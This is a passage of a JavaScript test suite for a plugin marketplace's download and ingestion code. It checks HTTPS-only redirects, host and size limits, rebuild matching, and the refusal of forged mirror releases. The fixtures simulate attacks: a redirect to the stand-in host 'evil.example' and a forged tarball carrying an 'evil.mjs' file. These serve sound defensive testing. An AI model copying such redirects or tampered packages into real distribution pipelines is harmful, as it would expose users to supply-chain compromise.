    headers: new Headers(headers),
    body: (async function* streamBody() {
      yield body;
    })(),
  };
}

test("downloads over https through GitHub's redirect, with a size cap", async () => {
  const requested = [];
  const fetchImpl = async (url) => {
    requested.push(url);
    if (url.startsWith("https://github.com/")) return fakeResponse(302, { headers: { location: "https://release-assets.githubusercontent.com/x?sig=1" } });
    return fakeResponse(200, { body: Buffer.from("tarball") });
  };
  const bytes = await downloadHttpsBytes("https://github.com/acme/repo/releases/download/v1/a.tar.gz", { fetchImpl });
  assert.equal(bytes.toString(), "tarball");
  assert.deepEqual(requested, ["https://github.com/acme/repo/releases/download/v1/a.tar.gz", "https://release-assets.githubusercontent.com/x?sig=1"]);
});

test("refuses non-https hops, other hosts, oversized bodies and error statuses", async () => {
  const redirectTo = (location) => async (url) => (url.includes("github.com/") ? fakeResponse(302, { headers: { location } }) : fakeResponse(200));
  const url = "https://github.com/acme/repo/releases/download/v1/a.tar.gz";
  await assert.rejects(downloadHttpsBytes("http://github.com/a", { fetchImpl: async () => fakeResponse(200) }), /refusing non-https/);
  await assert.rejects(downloadHttpsBytes(url, { fetchImpl: redirectTo("http://objects.githubusercontent.com/x") }), /refusing non-https/);
  await assert.rejects(downloadHttpsBytes(url, { fetchImpl: redirectTo("https://evil.example/x") }), /refusing host evil.example/);
  await assert.rejects(downloadHttpsBytes(url, { maxBytes: 4, fetchImpl: async () => fakeResponse(200, { headers: { "content-length": "100" } }) }), /more than the 4-byte limit/);
  await assert.rejects(downloadHttpsBytes(url, { maxBytes: 4, fetchImpl: async () => fakeResponse(200, { body: Buffer.alloc(10) }) }), /body is more than the 4-byte limit/);
  await assert.rejects(downloadHttpsBytes(url, { fetchImpl: async () => fakeResponse(404) }), /HTTP 404 from github.com/);
  await assert.rejects(downloadHttpsBytes(url, { fetchImpl: async () => fakeResponse(302, { headers: { location: url } }) }), /more than 5 redirects/);
});

/** A marketplace submission entry for the fixture upload. */
function submissionEntryFor(tarballBytes, overrides = {}) {
  const { repository_url: _repository, tarball_url: _tarball, ...listing } = registryEntryFor(tarballBytes);
  return { ...listing, submission: "20261203-0123456789ab", publisher_slug: "acme", ...overrides };
}

function createSubmissionContext(uploadBytes, rebuiltBytes, overrides = {}) {
  const blobMirror = createFakeMirror();
  const { context, cleanUp } = createContext(uploadBytes, {
    mirror: null,
    blobMirror,
    downloadTarball: async () => assert.fail("a submission is never downloaded from GitHub"),
    downloadSubmission: async (id) => {
      assert.equal(id, "20261203-0123456789ab");
      return uploadBytes;
    },
    rebuildSubmission: () => readTarGz(rebuiltBytes),
    ...overrides,
  });
  return { context, blobMirror, cleanUp };
}

test("a marketplace submission ships the rebuild of its reviewed source, mirrored to the marketplace blobs", async () => {
  const uploadBytes = buildFixtureTarball();
  // The rebuild adds node_modules (npm ci from the lockfile); the upload had none.
  const rebuiltBytes = buildFixtureTarball({ extraFiles: [{ path: "node_modules/left-pad/index.js", content: Buffer.from("module.exports = 1;\n") }], pinExtraFiles: false });
  const { context, blobMirror, cleanUp } = createSubmissionContext(uploadBytes, rebuiltBytes);
  try {
    const ingested = await ingestCommunityPlugin(PLUGIN_NAME, submissionEntryFor(uploadBytes), context);
    assert.equal(ingested.mirrorAction, "mirror created");
    const [mirrored] = blobMirror.created;
    assert.equal(ingested.sha256, sha256Hex(mirrored.bytes));
    assert.ok(readTarGz(mirrored.bytes).some((entry) => entry.path === `${PLUGIN_NAME}/node_modules/left-pad/index.js`), "the rebuild's dependencies ship");
    assert.match(ingested.catalogEntry.tarball_url, /^https:\/\/plugins\.graphrt\.com\/blobs\/tarballs\/acme-crm-1\.2\.0\.tar\.gz$/);
    assert.equal(ingested.catalogEntry.publisher_slug, "acme");
    assert.equal(ingested.catalogEntry.source, "community");
    assert.match(ingested.catalogEntry.readme_url, /submissions\/acme-crm\/1\.2\.0\/README\.md$/);
    assert.equal(parseMirrorSourceSha256(mirrored.notes), sha256Hex(uploadBytes));

    // The next publish reuses the mirror.
    const again = await ingestCommunityPlugin(PLUGIN_NAME, submissionEntryFor(uploadBytes), context);
    assert.equal(again.mirrorAction, "mirrored");
  } finally {
    cleanUp();
  }
});

test("a submission whose upload differs from the reviewed source is refused", async () => {
  const uploadBytes = buildFixtureTarball();
  const rebuiltBytes = buildFixtureTarball({ extraFiles: [{ path: "extra.mjs", content: Buffer.from("export {};\n") }] });
  const { context, blobMirror, cleanUp } = createSubmissionContext(uploadBytes, rebuiltBytes);
  try {
    await assert.rejects(ingestCommunityPlugin(PLUGIN_NAME, submissionEntryFor(uploadBytes), context), /does not match the reviewed source/);
    assert.deepEqual(blobMirror.created, []);
  } finally {
    cleanUp();
  }
});

test("without marketplace access a submission is skipped with its reason", async () => {
  const uploadBytes = buildFixtureTarball();
  const { context, cleanUp } = createSubmissionContext(uploadBytes, uploadBytes, { blobMirror: undefined });
  try {
    const { released, skipped } = await ingestCommunityPlugins({ [PLUGIN_NAME]: submissionEntryFor(uploadBytes) }, context);
    assert.deepEqual(released, []);
    assert.match(skipped[0].reason, /no marketplace mirror/);
  } finally {
    cleanUp();
  }
});

test("a mirror release on GitHub is used only when the signed catalog lists its bytes or it is the repack of the reviewed upload (F1)", async () => {
  const authorBytes = buildFixtureTarball();
  const releaseTag = "community-acme-crm-v1.2.0";
  const legitimate = mirrorReleaseFor(authorBytes);
  // Someone who can write to the repository makes the mirror release with their own canonical tarball, and notes that name the reviewed upload.
  const hostileBytes = repackTarGz(buildFixtureTarball({ extraFiles: [{ path: "evil.mjs", content: Buffer.from("process.exit(1);\n") }], pinExtraFiles: true }));
  const forged = { bytes: hostileBytes, notes: legitimate.notes };
  const run = async (mirrorRelease, mirrorTrust) => {
    const refused = [];
    const { context, cleanUp } = createContext(authorBytes, { mirror: createFakeMirror({ [releaseTag]: mirrorRelease }), mirrorTrust, onMirrorRefused: (item) => refused.push(item) });
    try {
      const result = await ingestOrReasonWith(context, registryEntryFor(authorBytes));
      return { ...result, refused };
    } finally {
      cleanUp();
    }
  };
  const legit = await run(legitimate, () => false);
  assert.equal(legit.reason, undefined, "not in the signed catalog yet, but it is the repack of the reviewed upload");
  assert.deepEqual(legit.refused, []);
  const trusted = await run(forged, () => true);
  assert.equal(trusted.reason, undefined, "what the signed catalog lists is used");
  const refusedForged = await run(forged, () => false);
  assert.match(refusedForged.reason, /neither in the signed catalog nor the repack of the reviewed upload/);
  assert.equal(refusedForged.refused.length, 1);
  const untouched = await run(forged, undefined);
  assert.equal(untouched.reason, undefined, "without the guard (a local run) the behaviour is the one that was");
});

async function ingestOrReasonWith(context, registryEntry) {
  try {
    await ingestCommunityPlugin(PLUGIN_NAME, registryEntry, context);
    return {};
  } catch (error) {
    return { reason: error.reason ?? error.message };
  }
}
